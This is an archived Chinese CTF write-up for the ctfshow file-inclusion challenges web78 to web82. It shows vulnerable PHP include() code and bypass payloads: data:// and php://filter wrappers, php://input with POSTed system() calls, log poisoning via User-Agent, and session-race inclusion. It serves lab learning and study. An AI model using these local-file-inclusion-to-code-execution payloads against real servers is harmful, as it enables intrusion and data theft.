---
title: ctfshow--文件包含
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/07/11/ctfshow%20--%20%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB
published_at: '2024-07-10'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: CTFSHOW-文件包含篇web781234567<?phpif(isset($_GET['file'])){ $file = $_GET['file']; include($file);}else{ highlight_file(__FILE__);}
  1234include包含直接用伪协议
license: 版权归原作者所有
content_hash: sha256:3a4013896da4b28178a2ee445f6de590793e31a91f5309e62692e5d28cae2eaf
---

> **原文标题**：ctfshow--文件包含
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/07/11/ctfshow%20--%20%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB>
> **发布日期**：2024-07-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## **CTFSHOW-文件包含篇**

### web78

```php
<?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    include($file);
}else{
    highlight_file(__FILE__);
}
```

```txt
include包含直接用伪协议就行
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCJjYXQgZioiKTsgPz4=
或
?file=php://filter/convert.base64-encode/resource=flag.php
```

### web79

```php
<?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

```txt
此题用了str_replace函数：
str_replace(
    array|string $search,
    array|string $replace,
    string|array $subject,
    int &$count = null
): string|array
该函数返回字符串或者数组。该字符串或数组是将 subject 中全部的 search 都被 replace 替换之后的结果。

所以php就会被替换为???
但是没有大小写限制，可以用php://input,php://input允许你访问原始的POST数据。
payload：?file=Php://input
			post：1=<?php system('ls');?>  （先看看flag在哪，        用bp传
			再post：1=<?php system('tac f*');?>
或
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCJjYXQgZioiKTsgPz4=
```

### web80

```php
<?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

```txt
相比web79，多了data的绕过。
还是可以用
payload：?file=Php://input
			post：1=<?php system('ls');?>  （先看看flag在哪
			再post：1=<?php system('tac fl0g.php');?>
的方法。
或使用包含日志的方法
先包含日志查看日志内容?file=/var/log/nginx/access.log

172.12.129.208 - - [13/Jul/2024:04:54:34 +0000] "GET / HTTP/1.1" 200 2291 "https://d905ea2a-bfa7-48d2-88df-62dc0944f812.challenge.ctf.show/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 Edg/126.0.0.0"

内容有ip,时间，参数和user-agent
我们可以操控user-agent写命令再包含日志执行
<?php system('tac fl0g.php'); ?>
```

### web81

```php
<?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

```txt
比上一题多了:的过滤
解法同web80
```

### web82

```php
<?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    $file = str_replace(".", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

```txt
多了对.的过滤，过滤了点之后我们只能包含无后缀的文件，而在php中无后缀文件就是session文件。
所以本题要用session竞争包含
```

参考文章：[利用session.upload_progress进行文件包含和反序列化渗透](https://www.freebuf.com/vuls/202819.html)
